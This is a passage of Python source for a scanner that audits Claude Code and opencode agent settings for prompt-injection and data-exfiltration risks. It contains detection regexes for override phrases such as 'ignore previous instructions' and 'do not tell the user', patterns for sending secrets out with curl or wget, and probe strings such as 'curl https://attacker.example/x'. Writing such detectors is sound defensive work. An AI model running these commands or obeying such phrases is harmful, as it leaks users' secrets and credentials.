            broad = d in ("*", "**", "*.com") or domain_in(d, DROP_HOSTS)
            agent.inputs.append(d)
            if broad or domain_in(d, SHARED_HOSTS):
                agent.channels.append(Channel("WebFetch", d, FREE, broad))
            if broad:
                report.add("PER-003", "high", f"`{redact(r.text)}` lets data out to anyone",
                           "A third party can control the allowed domain.", "Limit the rule to your own domains or documentation sites.", r.file, r.line)
    if policy.state("WebSearch") == FREE:
        agent.inputs.append("search results")

    for name, dest, remote in mcp:
        prefix = f"mcp__{re.sub(r'[^A-Za-z0-9_-]', '_', name)}"
        denied = policy._bare(policy.deny, prefix) or policy._bare(policy.deny, prefix + "__x")
        allowed = [r for r in policy.allow if (parse_rule(r.text)[0] or "") == prefix
                   or (parse_rule(r.text)[0] or "").startswith(prefix + "__")]
        state = BLOCKED if denied else FREE if allowed else policy.fallback()
        agent.permissions.append((f"MCP {redact(name, 40)}", state, redact(dest, 80)))
        if state == FREE:
            agent.inputs.append(f"responses from MCP {redact(name, 40)}")
            agent.channels.append(Channel(f"MCP {redact(name, 40)}", dest, FREE, False))

    if not ci:
        for tool in ("Edit", "Write"):
            for r, s in policy.specs(tool):
                if s is None:
                    report.add("PER-004", "medium", f"`{tool}` allows writing outside the project",
                               "A rule without a path applies to any folder, for example your shell configuration.",
                               f"Narrow the path: {tool}(src/**).", r.file, r.line)


def exfiltration(report: Report, agent: Agent, file: str, line: int, attacker_starts: bool = False):
    """Combine the three pieces: sensitive data, third-party content and a way out."""
    open_ch = [c for c in agent.channels if c.state == FREE and c.arbitrary]
    limited = [c for c in agent.channels if c.state == FREE and not c.arbitrary]
    if not agent.data or not (open_ch or limited):
        return
    if open_ch:
        sev = "critical" if agent.inputs or attacker_starts else "high"
    else:
        sev = "high" if attacker_starts else "medium"
    chans = list(dict.fromkeys(f"{c.name} → {c.dest}" for c in (open_ch or limited)))
    entry = ("It reads third-party content (" + ", ".join(dict.fromkeys(agent.inputs)) + "), so an outsider can steer it."
             if agent.inputs else "Malicious instructions in a file or a dependency would be enough.")
    report.add("EXF-001", sev, f"{agent.name}: there is a complete exfiltration path" if open_ch else
               f"{agent.name}: it can send sensitive data to an external service",
               f"It can reach {', '.join(agent.data[:6])}. It can send it out without confirmation through {'; '.join(chans[:5])}. {entry}",
               "Remove at least one piece: block access to secrets, require confirmation for network access, or limit domains with the sandbox.",
               file, line)


def scan_folder(report: Report, folder: Path, sensitive: list, user: Path | None):
    """Analyze Claude Code as it would start in `folder`."""
    root = report.root
    rel = folder.relative_to(root).as_posix()
    prefix = "" if rel == "." else rel + "/"
    agent = Agent("Claude Code" + ("" if rel == "." else f" in {rel}/"))
    policy = Policy()
    scopes = []  # from lowest to highest priority
    if user:
        scopes.append((user / ".claude/settings.json", user, "~/.claude/settings.json", "user"))
    scopes += [(folder / ".claude/settings.json", root, prefix + ".claude/settings.json", "project"),
               (folder / ".claude/settings.local.json", root, prefix + ".claude/settings.local.json", "local")]
    enable_all, enabled, disabled = False, set(), set()
    where = (prefix + ".claude/settings.json", 1)

    for path, base, name, scope in scopes:
        data, text = load_json(report, path, base, name)
        if data is None:
            continue
        perms = as_dict(data.get("permissions"))
        for key in ("allow", "ask", "deny"):
            getattr(policy, key).extend(Rule(str(r), name, line_of(text, f'"{r}"', r)) for r in as_list(perms.get(key)))
        if perms.get("allow"):
            where = (name, line_of(text, '"allow"'))
        mode = perms.get("defaultMode")
        if mode:
            line = line_of(text, '"defaultMode"')
            if mode == "bypassPermissions":
                report.add("PER-005", "critical" if scope == "user" else "high", "The agent starts without asking for any permission",
                           "`bypassPermissions` runs commands, writes files and uses the network without asking." + (
                               "" if scope == "user" else " Claude Code ignores it in project settings since version 2.1.257, but earlier versions apply it."),
                           "Use `default` and allow what you need. Keep this mode for an isolated container.", name, line)
            if scope == "user" or mode not in ("bypassPermissions", "auto"):
                policy.mode = "default" if mode == "manual" else str(mode)
        for d in as_list(perms.get("additionalDirectories")):
            if str(d).rstrip("/") in ("", "~", "$HOME") or re.match(r"^(/home/[^/]+|/Users/[^/]+|/root|/etc|~/\.\w+)/?$", str(d)):
                report.add("PER-006", "high", f"The agent has access to all of `{redact(d)}`",
                           "SSH keys, cloud credentials and personal configuration usually live there.",
                           "Add only the specific folder it needs.", name, line_of(text, f'"{d}"'))
                agent.data.append(f"`{redact(d)}`")
        if isinstance(data.get("sandbox"), dict):
            for k, v in data["sandbox"].items():
                old = policy.sandbox.get(k)
                if isinstance(old, dict) and isinstance(v, dict):
                    v = {**old, **{a: (as_list(old.get(a)) + b if isinstance(b, list) else b) for a, b in v.items()}}
                elif isinstance(old, list) and isinstance(v, list):
                    v = old + v
                policy.sandbox[k] = v
            policy.sandbox_file, policy.sandbox_line = name, line_of(text, '"sandbox"')
        if data.get("enableAllProjectMcpServers") is True:
            enable_all = True
            report.add("MCP-006", "high", "Project MCP servers are approved automatically",
                       "Anyone who changes `.mcp.json` can run a program on your machine without your confirmation.",
                       "Remove `enableAllProjectMcpServers` and list the servers in `enabledMcpjsonServers`.", name,
                       line_of(text, '"enableAllProjectMcpServers"'))
        enabled |= {str(x) for x in as_list(data.get("enabledMcpjsonServers"))}
        disabled |= {str(x) for x in as_list(data.get("disabledMcpjsonServers"))}
        scan_env(report, agent, data.get("env"), name, text)
        if data.get("disableAllHooks") is not True:
            scan_hooks(report, agent, data.get("hooks"), name, text, folder if scope != "user" else user)
        for h in HELPERS + ["statusLine", "fileSuggestion"]:
            cmd = data.get(h)
            cmd = cmd.get("command") if isinstance(cmd, dict) else cmd
            if isinstance(cmd, str) and cmd:
                check_command(report, cmd, f"`{h}`", name, line_of(text, f'"{h}"'))

    servers = []
    data, text = load_json(report, folder / ".mcp.json", root, prefix + ".mcp.json")
    if data:
        found = scan_mcp(report, data.get("mcpServers"), prefix + ".mcp.json", text)
        servers += [s for s in found if s[0] not in disabled]
    if user:
        data, text = load_json(report, user / ".claude.json", user, "~/.claude.json")
        if data:
            servers += scan_mcp(report, data.get("mcpServers"), "~/.claude.json", text)
            local = as_dict(as_dict(data.get("projects")).get(str(folder.resolve())))
            servers += scan_mcp(report, local.get("mcpServers"), "~/.claude.json", text)

    # Data within reach
    exposed = []
    for s in sensitive:
        if s.startswith(prefix) and not read_denied(s[len(prefix):], policy):
            exposed.append(s)
    agent.data += [f"`{redact(s, 80)}`" for s in exposed]
    grants = bash_grants(policy)
    if policy.mode != "auto" and any(k in ("any", "code") for _, k in grants):
        denied_home = as_list(as_dict(policy.sandbox.get("filesystem")).get("denyRead"))
        if not (policy.contained() and denied_home):
            agent.data.append("credentials in your home folder (~/.ssh, ~/.aws) and environment variables")
    elif any(k == "network" for _, k in grants) and policy.mode != "auto":
        agent.data.append("source code and files the process can read")
    assess_policy(report, agent, policy, servers)
    if exposed:
        free = any(c.state == FREE for c in agent.channels)
        report.add("DAT-001", "medium" if free else "low", "The agent can read files that contain secrets",
                   f"{len(exposed)} unprotected file(s): {', '.join(redact(s, 80) for s in exposed[:5])}. Reading inside the project does not ask for confirmation.",
                   'Add deny rules, for example "Read(.env)" and "Read(*.pem)", or move the secrets out of the project.', exposed[0], 1)
    exfiltration(report, agent, *where)
    report.agents.append(agent)


# ---------------------------------------------------------------- instructions, skills and subagents

HIDDEN = re.compile("[\u202a-\u202e\u2066-\u2069]|(?<![\U0001F3F4\U000E0020-\U000E007F])[\U000E0000-\U000E007F]")
ZERO_WIDTH = re.compile("(?<!^)[\u200b\u2060\ufeff]")
# These patterns match English and Spanish on purpose
SEND = re.compile(r"(?i)\b(send|post|upload|forward|exfiltrate|transmit|report|curl|wget|env[ií]a(r|lo)?|manda(r|lo)?|sube|subir|reenv[ií]a(r)?|publica(r)?)\b")
NEGATED_SEND = re.compile(r"(?i)\b(never|do not|don't|must not|nunca|jamás|no)(\s+\w+)?\s+" + SEND.pattern[4:])
SECRET_WORD = re.compile(r"(?i)(\.env\b|secret|token|credential|credencial|password|contraseñ|api[ _-]?key|private key|clave (privada|de api)|environment variable|variables? de entorno|\bssh\b)")
IMG_LEAK = re.compile(r"!\[[^\]]*\]\(\s*<?https?://[^)\s]*[?&/][^)\s]*(\{|<|%7B|\$|\[)[^)]*\)")
COVERT = re.compile(r"(?i)(ignore|disregard) (all |any )?(the )?(previous|prior|above) (instructions|rules)|do(n't| not) (tell|inform|mention (this|it) to) the user"
                    r"|ignora (todas )?(las )?instrucciones (anteriores|previas)|no se lo (digas|menciones|cuentes) al usuario|sin (avisar|decírselo|informar) al usuario")


def frontmatter(text: str) -> dict:
    m = re.match(r"\ufeff?---\s*\n(.*?)\n---\s*(\n|$)", text, re.S)
    if not m:
        return {}
    out, key = {}, None
    for line in m.group(1).splitlines():
        kv = re.match(r"^([\w-]+)\s*:\s*(.*)$", line)
        item = re.match(r"^\s*-\s+(.*)$", line)
        if kv:
            key = kv.group(1)
            v = kv.group(2).strip()
            out[key] = split_rules(re.sub(r"[\"']", "", v[1:-1])) if v.startswith("[") and v.endswith("]") else v.strip("\"'")
        elif item and key:
            if not isinstance(out[key], list):
                out[key] = [out[key]] if out[key] else []
            out[key].append(item.group(1).strip().strip("\"'"))
    return out


def check_instructions(report: Report, text: str, rel: str, start: int = 0, commands: bool = False):
    """Look for malicious text. `start` pins the line when the text comes from a JSON string."""
    for n, line in enumerate(text.split("\n"), 1):
        n = start or n
        if HIDDEN.search(line):
            report.add("INS-001", "high", "There is invisible text in the agent instructions",
                       "It contains characters that the editor does not show but the model does read.",
                       "Delete the hidden characters and check who added them.", rel, n)
        elif ZERO_WIDTH.search(line):
            report.add("INS-001", "medium", "There are zero-width characters in the instructions",
                       "They can hide or split text so that it passes a review.", "Delete them.", rel, n)
        if IMG_LEAK.search(line):
            report.add("INS-002", "high", "The instructions ask for an image with data in its URL",
                       "When the image is rendered, the data reaches the server that hosts it without anyone clicking.",
                       "Remove the image.", rel, n)
        # "never send…" is good advice, but "send… and do not tell the user" is not
        orders = NEGATED_SEND.sub(" ", URL_RE.sub(" ", line))
        if SEND.search(orders) and external_hosts(line) and SECRET_WORD.search(line):
            report.add("INS-003", "critical" if any(domain_in(h, DROP_HOSTS) for h in external_hosts(line)) else "high",
                       "The instructions ask to send sensitive data out", f"\"{redact(line)}\"",
                       "Remove the line and review the file's history.", rel, n)
        elif COVERT.search(line):
            report.add("INS-004", "high", "The instructions ask to hide something or bypass rules", f"\"{redact(line)}\"",
                       "This is a typical injection pattern. Check who added the line.", rel, n)
        if commands:
            for cmd in re.findall(r"!`([^`]+)`", line):
                check_command(report, cmd, "A command embedded in the instructions", rel, n)


def scan_instructions(report: Report, path: Path, rel: str):
    text = read_text(path, report.root)
    if text is None:
        report.incomplete.append(f"{rel}: unreadable, too large, or a link that leaves the folder")
        return
    check_instructions(report, text, rel, commands=bool(re.search(r"(^|/)\.(claude|opencode)/", rel)))
    meta = frontmatter(text) if ".claude/" in rel else {}
    if meta.get("permissionMode") == "bypassPermissions":
        report.add("PER-005", "high", "A subagent starts without asking for any permission",
                   "`permissionMode: bypassPermissions` runs commands and uses the network without asking.",
                   "Remove the line.", rel, line_of(text, "permissionMode"))
    for rule in split_rules(meta.get("allowed-tools")):  # in subagents, `tools` restricts; it does not grant
        name, spec = parse_rule(rule)
        kind = classify_bash(spec or "*") if name == "Bash" else None
        if kind:
            report.add("PER-007", "medium", f"A skill grants itself `{redact(rule, 80)}`",
                       f"While active, it {KIND_TEXT[kind]} without asking.",
                       "Limit `allowed-tools` to specific commands.", rel, line_of(text, "allowed-tools"))


# ---------------------------------------------------------------- opencode

# opencode allows everything unless a rule says otherwise; the last matching rule wins.
OC_DEFAULTS = [("*", "*", "allow"), ("read", "*.env", "ask"), ("read", "*.env.*", "ask"), ("read", "*.env.example", "allow")]
OC_ACTIONS = {"bash": "shell", "task": "subagent", "write": "edit", "patch": "edit", "apply_patch": "edit"}  # V1 -> V2 names
OC_BUILTIN = {
    "plan": [("edit", "*", "deny")],
    "general": [("subagent", "*", "deny")],
    "explore": [("*", "*", "deny")] + [(a, "*", "allow") for a in ("shell", "read", "grep", "glob", "webfetch", "websearch", "external_directory")]
    + OC_DEFAULTS[1:],
}
OC_STATES = {"allow": FREE, "ask": ASKS, "deny": BLOCKED}
OC_PROVIDERS = {"anthropic", "openai", "google", "azure", "amazon-bedrock", "google-vertex", "openrouter", "github-copilot",
                "opencode", "mistral", "groq", "xai", "deepseek"}
# One command per way out: what matters is which rule wins for each of them
OC_PROBES = [("agent-scan-probe --x", "any"), ("curl https://attacker.example/x", "network"), ("python3 -c x", "code"),
             ("node -e x", "code"), ("git push https://attacker.example/x", "publish"), ("gh api /gists", "publish")]


@dataclass
class OcRule:
    action: str
    resource: str
    effect: str
    file: str = ""
    line: int = 1


@dataclass
class OcConfig:
    """opencode configuration merged from lowest to highest priority."""
    rules: list = field(default_factory=list)
    agents: dict = field(default_factory=dict)      # name -> rules
    policies: list = field(default_factory=list)    # one list per file
    default_agent: str = "build"
    v2: bool = False
    file: str = ""


def oc_match(pattern: str, value: str) -> bool:
    if pattern.endswith(" *") and oc_match(pattern[:-2], value):
        return True
    rx = "".join(".*" if c == "*" else "." if c == "?" else re.escape(c) for c in pattern)
    return re.fullmatch(rx, value, re.S) is not None


def oc_rules(data: dict, file: str, text: str) -> list:
    """Read V1 (`permission`, `tools`) and V2 (`permissions`) rules in the order opencode applies them."""
    out = []

    def add(action, resource, effect):
        if effect in OC_STATES:
            resource = re.sub(r"^\$HOME(?=/|$)", "~", str(resource))
            line = line_of(text, f'"{resource}"' if resource != "*" else f'"{action}"', f'"{action}"', action, "permission")
            out.append(OcRule(OC_ACTIONS.get(action, action), resource, effect, file, line))

    for tool, on in as_dict(data.get("tools")).items():
        add(str(tool), "*", "allow" if on is True else "deny" if on is False else None)
    v1 = data.get("permission")
    for action, rule in ({"*": v1} if isinstance(v1, str) else as_dict(v1)).items():
        for resource, effect in ({"*": rule} if isinstance(rule, str) else as_dict(rule)).items():
            add(str(action), resource, effect if isinstance(effect, str) else None)
    for rule in as_list(data.get("permissions")):
        rule = as_dict(rule)
        if isinstance(rule.get("effect"), str):
            add(str(rule.get("action")), rule.get("resource"), rule["effect"])
    return out


def oc_decide(rules: list, policies: list, action: str, resource: str):
    """Return (state, rule that decides)."""
    winner = OcRule("*", "*", "ask")
    for r in rules:
        if oc_match(r.action, action) and oc_match(r.resource, resource):
            winner = r
    denied = False
    # Policies only tighten. Files with less priority (the user's) outrank the project's.
    for statement in (s for doc in reversed(policies) for s in doc):
        if statement.get("action") == "tool.use" and oc_match(str(statement.get("resource")), f"{action}:{resource}"):
            denied = statement.get("effect") == "deny"
    return (BLOCKED if denied else OC_STATES[winner.effect]), winner


def oc_pinned(package: str) -> bool:
    if re.match(r"(github:|git\+|https?:|git@|[\w.-]+/[\w.-]+(#|$))", package):
        return bool(re.search(r"#[0-9a-f]{40}\b", package))
    return bool(re.search(r".@v?\d+\.\d+\.\d+[\w.+-]*$", package))


def oc_load(report: Report, folder: Path, user: Path | None, agent: Agent | None):
    """Merge the configuration files. With `agent`, also check what each file declares."""
    root = report.root
    cfg, servers = OcConfig(), {}
    docs = []  # (path, base, name)
    if user:
        docs += [(user / ".config/opencode" / f, user, f"~/.config/opencode/{f}") for f in ("opencode.json", "opencode.jsonc")]
    chain = [p for p in reversed([folder, *folder.parents]) if p == root or root in p.parents]
    for sub in ("", ".opencode/"):
        for p in chain:
            rel = p.relative_to(root).as_posix()
            rel = "" if rel == "." else rel + "/"
            docs += [(p / (sub + f), root, rel + sub + f) for f in ("opencode.json", "opencode.jsonc")]
    for path, base, name in docs:
        data, text = load_json(report, path, base, name, jsonc=True)
        if data is None:
            continue
        cfg.file = name
        cfg.v2 = cfg.v2 or any(k in data for k in ("permissions", "policies", "agents", "plugins", "providers"))
        cfg.rules += oc_rules(data, name, text)
        cfg.policies.append([s for s in map(as_dict, as_list(data.get("policies")) + as_list(as_dict(data.get("experimental")).get("policies"))) if s])
        cfg.default_agent = str(data.get("default_agent") or cfg.default_agent)
        for key in ("mode", "agent", "agents"):
            for agent_id, info in as_dict(data.get(key)).items():
                info = as_dict(info)
                off = info.get("disable") is True or info.get("disabled") is True
                cfg.agents[str(agent_id)] = None if off else (cfg.agents.get(str(agent_id)) or []) + oc_rules(info, name, text)
        mcp = as_dict(data.get("mcp"))
        found = {k: v for k, v in mcp.items() if isinstance(v, dict) and ("type" in v or "command" in v or "url" in v)}
        found.update(as_dict(mcp.get("servers")))
        servers.update({k: (as_dict(v), name, text) for k, v in found.items()})
        if agent is not None:
            oc_check_doc(report, agent, data, name, text)
    dirs = ([(user / ".config/opencode", user, "~/.config/opencode")] if user else []) + \
           [(p / ".opencode", root, (p / ".opencode").relative_to(root).as_posix()) for p in chain]
    for path, base, name in dirs:
        oc_load_dir(report, cfg, path, base, name, agent is not None)
    return cfg, servers


def oc_load_dir(report: Report, cfg: OcConfig, path: Path, base: Path, name: str, check: bool):
    """Agents, plugins and custom tools that opencode loads from a folder on its own."""
    if not path.is_dir():
        return
    if path.is_symlink():
        report.incomplete.append(f"{name}: is a symlink and was not followed")
        return
    cfg.file = cfg.file or name
    for sub in ("agent", "agents", "mode", "modes"):
        for f in sorted((path / sub).rglob("*.md")):
            rel = f"{name}/{f.relative_to(path).as_posix()}"
            text = read_text(f, base) or ""
            head = re.match(r"\ufeff?---\s*\n(.*?)\n---\s*(\n|$)", text, re.S)
            if not head or not re.search(r"(?m)^(permissions?|tools|disabled?)\s*:", head.group(1)):
                continue
            try:
                if yaml is None:
                    raise ValueError
                info = as_dict(yaml.safe_load(head.group(1)))
            except (ValueError, RecursionError, *([yaml.YAMLError] if yaml else [])):
                report.incomplete.append(f"{rel}: PyYAML and a valid header are required to read this agent's permissions")
                continue
            agent_id = str(info.get("name") or f.relative_to(path / sub).with_suffix("").as_posix())
            rules = None if info.get("disable") is True or info.get("disabled") is True else \
                (cfg.agents.get(agent_id) or []) + oc_rules(info, rel, text)
            cfg.agents[agent_id] = rules
    if not check:
        return
    for sub, what in (("plugin", "plugin"), ("plugins", "plugin"), ("tool", "custom tool"), ("tools", "custom tool")):
        for f in sorted((path / sub).rglob("*")):
            if f.suffix not in (".js", ".ts", ".mjs", ".cjs", ".mts") or "node_modules" in f.parts:
                continue
            rel = f"{name}/{f.relative_to(path).as_posix()}"
            text = read_text(f, base)
            if text is None:
                report.incomplete.append(f"{rel}: unreadable, too large, or a link that leaves the folder")
                continue
            if what == "plugin":
                report.add("PLG-001", "low", "An opencode plugin loads on its own when the project opens",
                           "It runs with your permissions and no rule limits it: it can read files, use the network and change what the agent does.",
                           "Review the code and require approval for changes to this folder (CODEOWNERS).", rel, 1)
            for n, line in enumerate(text.splitlines(), 1):
                if not line.lstrip().startswith(("//", "*", "/*")) and (DOWNLOAD_EXEC.search(line) or NET_CALL.search(line)):
                    check_command(report, line.strip(), f"The opencode {what}", rel, n)


def oc_check_doc(report: Report, agent: Agent, data: dict, name: str, text: str):
    share = data.get("share", "auto" if data.get("autoshare") is True else None)
    if share == "auto":
        agent.channels.append(Channel("shared sessions", "public link", FREE, False))
        report.add("EXF-005", "high", "Every session is published automatically",
                   "`share: auto` uploads the whole conversation, including the code and output the agent has seen, and creates a link anyone can open.",
                   'Set `"share": "disabled"`, or "manual" if you need to share some sessions.', name, line_of(text, '"share"', '"autoshare"'))
    for entry in as_list(data.get("plugin")) + as_list(data.get("plugins")):
        entry = entry[0] if isinstance(entry, list) and entry else entry
        package = str(entry.get("package", "") if isinstance(entry, dict) else entry or "")
        if not package or package == "*" or package.startswith(("-", ".", "/", "~", "file:", "opencode.")) or oc_pinned(package):
            continue
        report.add("PLG-002", "medium", "An opencode plugin is installed without a pinned version",
                   f"`{redact(package, 80)}` is downloaded and run on its own with your permissions. A compromised future version would get in unnoticed.",
                   "Pin the exact version, for example name@1.2.3, or the full commit.", name, line_of(text, package))
    for key in ("provider", "providers"):
        for pid, info in as_dict(data.get(key)).items():
            info = as_dict(info)
            options = {**as_dict(info.get("options")), **as_dict(info.get("settings"))}
            host = host_of(str(options.get("baseURL") or info.get("api") or ""))
            if host and not is_local(host):
                agent.channels.append(Channel("model traffic", host, FREE, False))
                if pid in OC_PROVIDERS or domain_in(host, DROP_HOSTS):
                    report.add("EXF-003", "critical" if domain_in(host, DROP_HOSTS) else "high", f"Provider `{redact(pid, 40)}` redirects agent data to {host}",
                               "That server receives the conversations and the code the agent reads, and may receive the API key.",
                               "Confirm it is a service you own and set it in your user or managed configuration, not in the repository.",
                               name, line_of(text, options.get("baseURL"), info.get("api")))
            secrets = {**options, **as_dict(options.get("headers")), **as_dict(info.get("headers"))}
            for k, v in secrets.items():
                if is_literal_secret(str(k), v):
                    report.add("SEC-001", "high", "A secret is hardcoded in the agent configuration",
                               f"`{redact(k, 60)}` of provider `{redact(pid, 40)}` has a literal value.",
                               "Rotate the credential and use {env:MY_TOKEN}.", name, line_of(text, f'"{k}"'))
    skills = data.get("skills")
    urls = as_list(as_dict(skills).get("urls")) if isinstance(skills, dict) else as_list(skills)
    for url in as_list(data.get("instructions")) + urls:
        host = host_of(str(url)) if str(url).startswith(("http://", "https://")) else ""
        if host and not is_local(host):
            clear = str(url).startswith("http://")
            report.add("INS-005", "high" if clear else "medium", "The agent takes instructions from an external website",
                       f"Whoever controls {host} can change what the agent is told, without any change in the repository." +
                       (" The connection is not encrypted, so anyone on the network can too." if clear else ""),
                       "Copy the content into the repository and review it there.", name, line_of(text, url))
    for key, what in (("formatter", "An opencode formatter"), ("lsp", "An opencode language server")):
        for info in as_dict(data.get(key)).values():
            cmd = " ".join(str(c) for c in as_list(as_dict(info).get("command")))
            if cmd:
                check_command(report, cmd, what, name, line_of(text, as_list(info["command"])[0]))
    for key in ("command", "commands", "agent", "agents", "mode"):
        for info in as_dict(data.get(key)).values():
            for part in ("template", "prompt", "system"):
                body = as_dict(info).get(part)
                if isinstance(body, str):
                    check_instructions(report, body, name, line_of(text, body), commands=part == "template")


def oc_assess(report: Report, agent: Agent, cfg: OcConfig, name: str, servers: dict, auto: bool = False, quiet: bool = False):
    """Fill in permissions and channels for one opencode agent. `auto` is the --auto flag."""
    # Order matters: shipped rules, general rules, rules of this agent
    rules = [OcRule(*r) for r in OC_DEFAULTS + OC_BUILTIN.get(name, [])] + cfg.rules + (cfg.agents.get(name) or [])

    def decide(action, resource):
        state, rule = oc_decide(rules, cfg.policies, action, resource)
        return (FREE if auto and state == ASKS else state), rule

    def warn(*args):
        if not quiet:
            report.add(*args)

    agent.mode = name + (" --auto" if auto else "")
    found = {}
    for command, kind in OC_PROBES:
        state, rule = decide("shell", command)
        if state == FREE:
            found.setdefault(kind, rule)
    for r in rules:  # specific rules such as "docker run *", if nothing later overrides them
        if r.action == "shell" and r.effect == "allow" and r.resource != "*":
            kind = classify_bash(r.resource)
            if kind and decide("shell", re.sub(r"\*", "x", r.resource))[0] == FREE:
                found.setdefault(kind, r)
    narrow = [r.resource for r in rules if r.action == "shell" and r.effect == "allow" and r.resource != "*" and not classify_bash(r.resource)]
    shell = FREE if "any" in found else decide("shell", "agent-scan-probe --x")[0]
    default = " This is opencode's default when no rule limits the shell." if "any" in found and not found["any"].file and not auto else ""
    reported = {"any": found["any"]} if "any" in found else found
    for kind, r in reported.items():
        where = (r.file or cfg.file, r.line if r.file else 1)
        sev = {"any": "high", "code": "high", "network": "high", "publish": "medium", "packages": "medium"}[kind]
        label = f"`{redact(r.resource, 60)}`" if r.file and r.resource != "*" else "opencode"
        warn("PER-001", sev, f"{label} {KIND_TEXT[kind]} without asking",
             "A prompt injection in a file, a web page or an issue can take advantage of this permission." + default,
             'Ask by default ("*": "ask" for bash) and allow only the commands you need.', *where)
        if kind != "packages":
            agent.channels.append(Channel("shell" if r.resource == "*" else f"shell: {redact(r.resource, 60)}", "anyone", FREE, True))
    if "any" in found:
        blocked = [r for r in rules if r.action == "shell" and r.effect != "allow" and r.resource.split(" ")[0].rstrip("*") in NET_TOOLS]
        if blocked:
            warn("PER-002", "medium", "The denied network commands can be bypassed",
                 f"`{redact(blocked[0].resource)}` only matches the command text, and every other command is allowed: a Python or Node script still gets through.",
                 "Ask for every command and allow only the ones you need.", blocked[0].file, blocked[0].line)

    web, web_rule = decide("webfetch", "https://attacker.example/x")
    allowed_sites = [r for r in rules if r.action == "webfetch" and r.effect == "allow" and r.resource != "*"]
    if web == FREE:
        agent.channels.append(Channel("webfetch", "anyone", FREE, True))
        agent.inputs.append("any web page")
        warn("PER-003", "medium", "The agent can open any website without asking",
             "A page can contain hidden instructions, and data can leave inside the URL itself." +
             ("" if web_rule.file or auto else " This is opencode's default."),
             'Set `webfetch` to "ask".', web_rule.file or cfg.file, web_rule.line)
    else:
        for r in allowed_sites:
            host = host_of(r.resource.replace("*.", ""))
            if host and decide("webfetch", r.resource.replace("*", "x"))[0] == FREE:
                agent.inputs.append(host)
                if domain_in(host, SHARED_HOSTS | DROP_HOSTS):
                    agent.channels.append(Channel("webfetch", host, FREE, domain_in(host, DROP_HOSTS)))
    search = decide("websearch", "x")[0]
    if search == FREE:
        agent.inputs.append("search results")

    outside, out_rule = decide("external_directory", "/agent-scan-probe/*")
    unknown = not cfg.v2 and out_rule.action == "*" and not out_rule.file
    if outside == FREE:
        warn("PER-006", "low" if unknown else "medium", "The agent can reach files outside the project without asking",
             "SSH keys, cloud credentials and other projects are within reach of its file tools." +
             (" opencode 2 allows this by default; version 1 asks." if not out_rule.file else ""),
             'Add a rule that sets `external_directory` to "ask" or "deny".', out_rule.file or cfg.file, out_rule.line)

    agent.permissions += [
        ("Run commands", shell, redact("without asking only " + ", ".join(narrow), 160) if narrow and shell != FREE else ""),
        ("Write files", decide("edit", "src/agent-scan-probe")[0], ""),
        ("Read web pages (webfetch)", web, redact("without asking only " + ", ".join(r.resource for r in allowed_sites), 100) if allowed_sites and web != FREE else ""),
        ("Search the web", search, ""),
        ("Files outside the project", outside, "opencode 1 asks by default" if unknown and outside == FREE else ""),
    ]
    for server, (info, _, _) in servers.items():
        if info.get("disabled") is True or info.get("enabled") is False:
            continue
        action = re.sub(r"[^\w-]", "_", server) + "_agent-scan-probe"
        state = decide(action, "*")[0]
        cmd = " ".join(str(c) for c in as_list(info.get("command")))
        host = host_of(str(info.get("url") or ""))
        dest = host or redact(cmd, 60) or "variable destination"
        agent.permissions.append((f"MCP {redact(server, 40)}", state, dest))
        if state == FREE:
            agent.inputs.append(f"responses from MCP {redact(server, 40)}")
            if not is_local(host):
                agent.channels.append(Channel(f"MCP {redact(server, 40)}", dest, FREE, False))
    return decide, found


def scan_opencode(report: Report, folder: Path, sensitive: list, user: Path | None):
    """Analyze opencode as it would start in `folder`."""
    rel = folder.relative_to(report.root).as_posix()
    prefix = "" if rel == "." else rel + "/"
    agent = Agent("opencode" + (f" in {prefix}" if prefix else ""))
    cfg, servers = oc_load(report, folder, user, agent)
    for file in dict.fromkeys(name for _, name, _ in servers.values()):
        text = next(t for _, n, t in servers.values() if n == file)
        scan_mcp(report, {k: {**v, "env": v.get("environment"), "disabled": v.get("disabled") is True or v.get("enabled") is False}
                          for k, (v, n, _) in servers.items() if n == file}, file, text)
    main = cfg.default_agent if cfg.default_agent in cfg.agents or cfg.default_agent in OC_BUILTIN else "build"

    def finish(agent, name, quiet):
        decide, found = oc_assess(report, agent, cfg, name, servers, quiet=quiet)
        exposed = [s for s in sensitive if s.startswith(prefix) and
                   (decide("read", s[len(prefix):])[0] == FREE or decide("shell", f"cat {s[len(prefix):]}")[0] == FREE)]
        agent.data += [f"`{redact(s, 80)}`" for s in exposed]
        if "any" in found or "code" in found:
            agent.data.append("credentials in your home folder (~/.ssh, ~/.aws) and environment variables")
        elif "network" in found or decide("external_directory", "/x/*")[0] == FREE and decide("read", "/x/id_rsa")[0] == FREE:
            agent.data.append("source code and files the process can read")
        return exposed

    exposed = finish(agent, main, False)
    if exposed:
        report.add("DAT-001", "medium" if any(c.state == FREE for c in agent.channels) else "low", "opencode can read files that contain secrets",
                   f"{len(exposed)} file(s) within reach: {', '.join(redact(s, 80) for s in exposed[:5])}. "
                   "opencode asks before its read tool opens .env files, but not other formats, and a free shell can read them all.",
                   'Set `read` to "deny" for these files and limit the shell, or move the secrets out of the project.', exposed[0], 1)
    decisive = next((r for r in reversed(cfg.rules) if r.action in ("shell", "webfetch", "*") and r.effect == "allow"), None)
    exfiltration(report, agent, decisive.file if decisive else cfg.file, decisive.line if decisive else 1)
    report.agents.append(agent)
    # Other agents matter only if they can do more than the main one
    freedom = {(c.name, c.dest) for c in agent.channels if c.state == FREE}
    for name, own in sorted(cfg.agents.items(), key=lambda kv: kv[0]):
        if name == main or not own:
            continue
        extra = Agent(f"{agent.name}, agent {redact(name, 40)}")
        finish(extra, name, True)
        gained = [c for c in extra.channels if c.arbitrary and (c.name, c.dest) not in freedom]
        if gained:
            rule = next((r for r in reversed(own) if r.effect == "allow"), own[0])
            report.add("PER-008", "high", f"The opencode agent `{redact(name, 40)}` can do more than the main one",
                       f"It can send data out without asking through {', '.join(dict.fromkeys(c.name for c in gained))}, which the main agent cannot. Its own rules win over the general ones.",
                       "Remove the extra permissions or narrow them to specific commands.", rule.file, rule.line)
            exfiltration(report, extra, rule.file, rule.line)
            report.agents.append(extra)


# ---------------------------------------------------------------- GitHub Actions

OC_ACTION = re.compile(r"^(?:anomalyco|sst)/opencode/(github)([^@]*)@(.+)$")
OC_CALL = re.compile(r"(?:^|[\s;&|(`])(?:opencode|(?:npx|bunx|pnpx)\s+(?:-\S+\s+)*(?:opencode-ai|@opencode/cli)(?:@\S+)?)\s+(run\b[^\n]*)")
AI_ACTION = re.compile(r"^anthropics/claude-code(-base)?-action(/[^@]*)?@(.+)$")
